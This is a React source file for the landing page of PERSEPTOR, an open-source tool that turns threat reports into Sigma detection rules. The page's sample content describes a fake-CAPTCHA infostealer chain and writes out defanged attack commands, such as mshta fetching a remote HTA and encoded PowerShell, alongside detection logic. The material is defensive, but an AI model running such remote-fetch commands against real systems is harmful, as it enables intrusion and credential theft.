/**
 * Landing: the lens hero, the six passes told by scroll, and the brief teaser.
 */

import React, { useCallback, useEffect, useRef, useState } from 'react';
import { Link, useNavigate } from 'react-router-dom';
import { useAppDispatch, useAppSelector } from '../store';
import { setUrl } from '../store/slices/analysisSlice';
import { Mark, Ticker, useCorpusSize, useDecode, usePrefersReducedMotion } from '../ui/components';
import { isPdf, setPendingFile } from '../lib/pending';
import './landing.css';

// The lens reads this sample. `k` marks indicators, `t` marks behaviors.
type Seg = [string, ('k' | 't')?];
const SAMPLE: Seg[] = [
  ['Victims landed on a page that imitated a '], ['CAPTCHA check', 't'],
  ['. Clicking the box silently copied a command to the clipboard, and the page asked them to press '], ['Win+R and paste it', 't'],
  ['. The pasted line launched '], ['mshta.exe', 'k'], [' against a remote HTA file hosted on '], ['verify-captcha[.]example', 'k'],
  [', which in turn spawned '], ['PowerShell with an encoded command', 't'], ['. The final payload, an infostealer, read saved '],
  ['browser credentials', 't'], [' and sent them to '], ['203.0.113[.]42', 'k'], [' over HTTPS. The HTA file hash was '],
  ['9f2c4b1e7a55d07e71a', 'k'], ['. Researchers observed the same lure on 40 compromised WordPress sites, each loading a script from '],
  ['cdn-assets[.]example', 'k'], [' that rendered the fake check only for Windows visitors. The stealer exited after uploading an archive named '],
  ['data.zip', 'k'], [' to the collection server. Earlier variants used the same clipboard technique but delivered a loader via '],
  ['cmd.exe and curl', 't'], ['. Defenders should look for '], ['explorer.exe', 'k'], [' spawning '], ['mshta.exe', 'k'],
  [' with a URL in the command line, PowerShell launched with '], ['-enc', 'k'], [' by mshta, and reads of the '], ['Login Data', 'k'],
  [' file by processes other than the browser. '],
];
const SAMPLE_TWICE = SAMPLE.concat(SAMPLE);

const STAGES = [
  {
    n: '01 · Fetch',
    h: ['It reads the page ', 'like you would.'],
    p: 'A headless browser renders the report, strips navigation and ads, and keeps text, tables and screenshots. PDFs and images go through OCR.',
  },
  {
    n: '02 · Extract',
    h: ['Indicators, ', 'minus the noise.'],
    p: "Hashes, domains, IPs, paths and registry keys come out. The publisher's own domain and contact addresses stay behind.",
  },
  {
    n: '03 · Map',
    h: ['Every technique ', 'shows its source.'],
    p: 'Each behavior is mapped to ATT&CK with the sentence it came from, so you can check the mapping instead of trusting it.',
  },
  { n: '04 · Write', h: ['One rule, ', 'five dialects.'], p: 'A Sigma rule first, then the same logic for Splunk, Elastic, Sentinel and QRadar.' },
  {
    n: '05 · Test',
    h: ['Proof it fires, ', 'before it ships.'],
    p: 'Each rule comes with an Atomic Red Team style test: the command, the events it should raise, and the cleanup.',
  },
  {
    n: '06 · Match',
    h: ['Checked against ', 'the community.'],
    p: 'Every draft is compared with SigmaHQ by its detection logic. You see which community rule already covers it, why it matched, and what that rule would add: false-positive filters, values you missed.',
  },
];

const TACTIC_STRIP: Array<[string, string, string?]> = [
  ['RE', 'Reconnaissance'], ['RD', 'Resource Development'], ['IA', 'Initial Access', 'T1189'], ['EX', 'Execution', 'T1204 · T1059'],
  ['PE', 'Persistence'], ['PR', 'Privilege Escalation'], ['ST', 'Stealth', 'T1218.005'], ['DI', 'Defense Impairment'], ['CA', 'Credential Access', 'T1555.003'],
  ['DS', 'Discovery'], ['LM', 'Lateral Movement'], ['CO', 'Collection'], ['C2', 'Command and Control'], ['EF', 'Exfiltration', 'T1041'], ['IM', 'Impact'],
];

const CHAIN: Array<[string, boolean]> = [
  ['chrome.exe → compromised site', false],
  ['explorer.exe · Win+R paste', true],
  ['mshta.exe https://verify-captcha[.]example/x.hta', true],
  ['powershell.exe -enc JABzAD0…', true],
  ['stealer reads Login Data', true],
  ['HTTPS → 203.0.113[.]42', true],
];

const SHOWN_AT = ['Black Hat Arsenal USA 2025', 'BSides Prishtina 2025', 'BSides Athens 2025', 'DEATHCon 2025'];

const Landing: React.FC = () => {
  const navigate = useNavigate();
  const dispatch = useAppDispatch();
  const isConnected = useAppSelector((s) => s.settings.isConnected);
  const reduce = usePrefersReducedMotion();
  const h1 = useDecode('Read the threat.');
  const corpus = useCorpusSize();
  const [url, setUrlInput] = useState('');
  const [dragging, setDragging] = useState(false);
  const [manualLens, setManualLens] = useState(false);
  const fieldRef = useRef<HTMLDivElement>(null);
  const raf = useRef(0);

  const start = useCallback(
    (mode: 'url' | 'pdf') => {
      const target = isConnected ? '/analyze' : '/engine';
      navigate(target, { state: { start: mode, next: '/analyze' } });
    },
    [isConnected, navigate]
  );

  const submit = (e: React.FormEvent) => {
    e.preventDefault();
    if (!url.trim()) return;
    dispatch(setUrl(url.trim()));
    start('url');
  };

  // Drop a PDF anywhere on the page.
  useEffect(() => {
    const over = (e: DragEvent) => {
      if (e.dataTransfer?.types.includes('Files')) {
        e.preventDefault();
        setDragging(true);
      }
    };
    const leave = (e: DragEvent) => {
      if (!e.relatedTarget) setDragging(false);
    };
    const drop = (e: DragEvent) => {
      e.preventDefault();
      setDragging(false);
      const file = e.dataTransfer?.files?.[0];
      if (isPdf(file)) {
        setPendingFile(file);
        start('pdf');
      }
    };
    window.addEventListener('dragover', over);
    window.addEventListener('dragleave', leave);
    window.addEventListener('drop', drop);
    return () => {
      window.removeEventListener('dragover', over);
      window.removeEventListener('dragleave', leave);
      window.removeEventListener('drop', drop);
    };
  }, [start]);

  const onLensMove = (e: React.MouseEvent<HTMLDivElement>) => {
    if (reduce) return;
    const el = e.currentTarget;
    const r = el.getBoundingClientRect();
    const x = e.clientX - r.left;
    const y = e.clientY - r.top;
    if (!manualLens) setManualLens(true);
    cancelAnimationFrame(raf.current);
    raf.current = requestAnimationFrame(() => {
      el.style.setProperty('--mx', `${x}px`);
      el.style.setProperty('--my', `${y}px`);
    });
  };
  const onLensLeave = () => {
    fieldRef.current?.style.removeProperty('--mx');
    fieldRef.current?.style.removeProperty('--my');
    setManualLens(false);
  };
  useEffect(() => () => cancelAnimationFrame(raf.current), []);

  return (
    <div className="landing">
      {dragging && (
        <div className="drop-veil" aria-live="polite">
          <p className="h-section">
            Drop the PDF. <span className="serif signal">We'll read it.</span>
          </p>
        </div>
      )}

      <Ticker />

      <header className="l-nav">
        <Link to="/" className="l-brand" aria-label="PERSEPTOR home">
          <Mark size={26} />
          PERSEPTOR
        </Link>
        <nav className="l-pill" aria-label="Primary">
          <Link to="/analyze">Analyze</Link>
          <Link to="/library">Library</Link>
          <Link to="/lab">Rule Lab</Link>
          <Link to="/coverage">Coverage</Link>
          <Link to="/engine">Engine</Link>
        </nav>
        <Link className="btn go" to={isConnected ? '/analyze' : '/engine'}>
          {isConnected ? 'Open workbench' : 'Connect engine'}
        </Link>
      </header>

      {/* Hero: the lens */}
      <section className="l-hero">
        <div className="lens-wrap" aria-hidden="true">
          <div
            ref={fieldRef}
            className={`lens-field${manualLens || reduce ? '' : ' auto'}`}
            onMouseMove={onLensMove}
            onMouseLeave={onLensLeave}
          >
            <p className="lens-text lens-base">{SAMPLE_TWICE.map((s) => s[0]).join('')}</p>
            <p className="lens-text lens-lit">
              {SAMPLE_TWICE.map(([text, kind], i) =>
                kind ? (
                  <span key={i} className={kind}>
                    {text}
                  </span>
                ) : (
                  <React.Fragment key={i}>{text}</React.Fragment>
                )
              )}
            </p>
            <div className="lens-ring">
              <i className="tick t" />
              <i className="tick b" />
              <i className="tick l" />
              <i className="tick r" />
              <span className="mono">perceiving</span>
            </div>
          </div>
        </div>

        <div className="l-hero-copy">
          <p className="lbl">Detection engineering · open source</p>
          <h1 className="display">
            <span className="l-decode" aria-label="Read the threat.">
              {h1}
            </span>
            <span className="serif signal rise l-h1b">Ship the detection.</span>
          </h1>
          <p className="lead l-sub">
            Paste a threat report and get detections back.{' '}
            <span className="dim">
              PERSEPTOR finds the indicators and techniques, maps them to ATT&amp;CK, and drafts Sigma rules and SIEM queries you can review, test
              and ship.
            </span>
          </p>
        </div>

        <form className="l-form" onSubmit={submit}>
          <label htmlFor="hero-url" className="lbl">
            Report URL or PDF
          </label>
          <div className="field">
            <span className="prompt" aria-hidden="true">
              ›
            </span>
            <input id="hero-url" type="url" placeholder="https://… or drop a PDF anywhere" value={url} onChange={(e) => setUrlInput(e.target.value)} />
            <button className="btn go lg" type="submit" disabled={!url.trim()}>
              Analyze <span aria-hidden="true">→</span>
            </button>
          </div>
        </form>
      </section>

      {/* Six passes */}
      <section className="pipe">
        <div className="wrap">
          <div className="l-sec-head">
            <h2 className="h-section">
              From report to rule, <span className="serif signal">in six passes.</span>
            </h2>
          </div>
          <div className="pipe-grid">
            <ol className="pipe-steps">
              {STAGES.map((s, i) => (
                <li key={s.n} className={`st st${i + 1}`}>
                  <span className="mono signal">{s.n}</span>
                  <h3>
                    {s.h[0]}
                    <span className="serif">{s.h[1]}</span>
                  </h3>
                  <p className="dim">{s.p}</p>
                </li>
              ))}
            </ol>
            <div>
              <div className="stage">
                <div className="stage-rail" aria-hidden="true">
                  <div className="rail-fill" />
                </div>
                <div className="stage-head">
                  <span className="lbl">Run #0142 · sample</span>
                  <span className="lbl signal">live</span>
                </div>

                <div className="layer l1">
                  <div className="browser">
                    <div className="browser-bar mono">
                      <i />
                      <i />
                      <span>research.example/2026/11/fake-captcha-infostealer</span>
                    </div>
                    <div className="browser-body">
                      <div className="sk" style={{ height: 22, width: '70%', background: '#1a201e' }} />
                      <div className="sk" style={{ width: '92%' }} />
                      <div className="sk" style={{ width: '88%' }} />
                      <div className="sk" style={{ width: '95%' }} />
                      <div className="shot mono">screenshot → OCR</div>
                      <div className="sk" style={{ width: '90%' }} />
                      <div className="sk" style={{ width: '60%' }} />
                    </div>
                    <div className="browser-foot mono">6,214 words · 3 tables · 2 images read</div>
                  </div>
                </div>

                <div className="layer l2 ioc-list">
                  {[
                    ['verify-captcha[.]example', 'domain'],
                    ['203.0.113[.]42', 'ipv4'],
                    ['9f2c4b1e…d07e71a', 'sha256'],
                  ].map(([v, t]) => (
                    <div key={v} className="ioc mono">
                      <span>{v}</span>
                      <span className="dim">{t}</span>
                    </div>
                  ))}
                  <div className="ioc dropped mono">
                    <span>research.example</span>
                    <span>publisher</span>
                  </div>
                </div>

                <div className="layer l3 map">
                  <div className="tactics mono">
                    {TACTIC_STRIP.map(([abbr, name, tech]) => (
                      <div key={abbr} title={name} className={tech ? 'lit' : undefined}>
                        {tech && <span className="vert">{tech}</span>}
                        <span>{abbr}</span>
                      </div>
                    ))}
                  </div>
                  <blockquote>
                    <p className="mono signal">T1218.005 · Mshta</p>
                    <p className="serif">“The pasted line launched mshta.exe against a remote HTA file…”</p>
                  </blockquote>
                </div>

                <div className="layer l4 write">
                  <div className="mono fmt">
                    <span className="on">Sigma</span>
                    <span>SPL</span>
                    <span>Elastic</span>
                    <span>Sentinel</span>
                    <span>QRadar</span>
                  </div>
                  <pre className="mono">
                    <b>title:</b> Mshta Launched From Explorer With Remote URL{'\n'}
                    <b>logsource:</b> {'{category: process_creation, product: windows}'}
                    {'\n'}
                    <b>detection:</b>
                    {'\n  selection:\n    ParentImage|endswith: \'\\explorer.exe\'\n    Image|endswith: \'\\mshta.exe\'\n    CommandLine|contains: [\'http://\', \'https://\']\n  condition: selection\n'}
                    <b>level:</b> high
                  </pre>
                </div>

                <div className="layer l5 test">
                  <pre className="mono">
                    <span className="signal">lab$</span> mshta.exe https://lab.local/test.hta{'\n'}
                    <span className="dim">{'  → Sysmon EID 1     Image=mshta.exe\n  → Security 4688    Parent=explorer.exe\n'}</span>
                    <span className="signal">{'  ✓ rule fired       Mshta Launched From Explorer…\n'}lab$</span> taskkill /im mshta.exe /f
                  </pre>
                </div>

                <div className="layer l6 match">
                  <div className="match-head">
                    <div>
                      <p className="lbl">Your draft vs. SigmaHQ</p>
                      <p className="match-title">Mshta Launched From Explorer With Remote URL</p>
                    </div>
                    <span className="verdict-pill">Already in SigmaHQ · 75</span>
                  </div>
                  <div className="match-up">
                    <p className="match-up-title">Remotely Hosted HTA File Executed Via Mshta.EXE</p>
                    <p className="mono dim">rules/windows/process_creation/proc_creation_win_mshta_http.yml</p>
                    <ul className="mono">
                      <li>
                        <b className="signal">=</b> Image ends with \mshta.exe
                      </li>
                      <li>
                        <b className="signal">=</b> CommandLine contains http://, https://
                      </li>
                      <li>
                        <b className="signal">=</b> Same ATT&amp;CK: T1218.005
                      </li>
                    </ul>
                  </div>
                  <div className="match-add">
                    <p className="lbl">It would add</p>
                    <ul className="mono">
                      <li>
                        <b className="signal">+</b> Also matches CommandLine contains ftp://
                      </li>
                    </ul>
                    <p className="lbl" style={{ marginTop: 14 }}>
                      Also related
                    </p>
                    <ul className="mono">
                      <li>
                        <b className="dim">~</b> Suspicious Explorer Process with Whitespace Padding - ClickFix/FileFix
                      </li>
                    </ul>
                  </div>
                </div>
              </div>
            </div>
          </div>
        </div>
      </section>

      {/* Brief teaser */}
      <section className="l-band">
        <div className="wrap split">
          <div className="reveal">
            <p className="lbl">The brief</p>
            <h2 className="h-section" style={{ marginTop: 24 }}>
              Replay the intrusion, <span className="serif signal">step by step.</span>
            </h2>
            <p className="body" style={{ marginTop: 28, maxWidth: 440 }}>
              Every brief walks the attack in order.{' '}
              <span className="dim">Each step shows what happened, the evidence, and which of your rules catches it. The gaps are marked, not hidden.</span>
            </p>
            <Link className="btn go lg" to="/library" style={{ marginTop: 36 }}>
              Open the library <span aria-hidden="true">→</span>
            </Link>
          </div>
          <div className="reveal chain-card" aria-label="Sample attack chain">
            {CHAIN.map(([label, caught], i) => (
              <div key={label} className="chain-row">
                <span className="mono dim">0{i + 1}</span>
                <span className={`mono chain-node${caught ? '' : ' gap'}${i === 2 ? ' hot' : ''}`}>{label}</span>
                <span className={`mono chain-tag ${caught ? 'signal' : 'amber'}`}>{caught ? 'CAUGHT' : 'GAP'}</span>
              </div>
            ))}
          </div>
        </div>
      </section>

      {/* Numbers */}
      <section className="l-band">
        <div className="wrap">
          <div className="grid-cells stats">
            {[
              [corpus ? corpus.toLocaleString('en-US') : '3,700+', 'SigmaHQ rules every draft is compared with'],
              ['4', 'SIEM query languages from one rule'],
              ['14', 'ATT&CK tactics on the coverage map'],
              ['3', 'Model providers. Bring your own key.'],
            ].map(([n, t]) => (
              <div key={n} className="reveal stat">
                <div className="stat-num">{n}</div>
                <p className="dim">{t}</p>
              </div>
            ))}
          </div>
          <div className="shown reveal">
            <span className="lbl">Shown at</span>
            {SHOWN_AT.map((s, i) => (
              <span key={s} className={i % 2 ? 'serif shown-alt' : 'shown-main'}>
                {s}
              </span>
            ))}
          </div>
        </div>
      </section>

      <footer className="l-foot">
        <div className="wrap l-foot-row">
          <div>
            <h2 className="l-foot-h">
              Your next report is
              <br />
              <span className="serif signal">already out there.</span>
            </h2>
            <Link className="btn go lg" to={isConnected ? '/analyze' : '/engine'} style={{ marginTop: 32 }}>
              Analyze a report <span aria-hidden="true">→</span>
            </Link>
          </div>
          <div className="mono l-foot-links">
            <a href="https://github.com/dipsh0v/PERSEPTOR" target="_blank" rel="noreferrer">
              GitHub
            </a>
            <Link to="/library">Library</Link>
            <Link to="/lab">Rule Lab</Link>
            <Link to="/engine">Engine</Link>
            <span>MIT licensed</span>
            <span>Built by Aytek Aytemur</span>
          </div>
        </div>
        <svg className="wordmark" viewBox="0 0 1000 170" aria-hidden="true" focusable="false">
          <text x="500" y="160" textAnchor="middle" textLength="992" lengthAdjust="spacing">
            PERSEPTOR
          </text>
        </svg>
      </footer>
    </div>
  );
};

export default Landing;
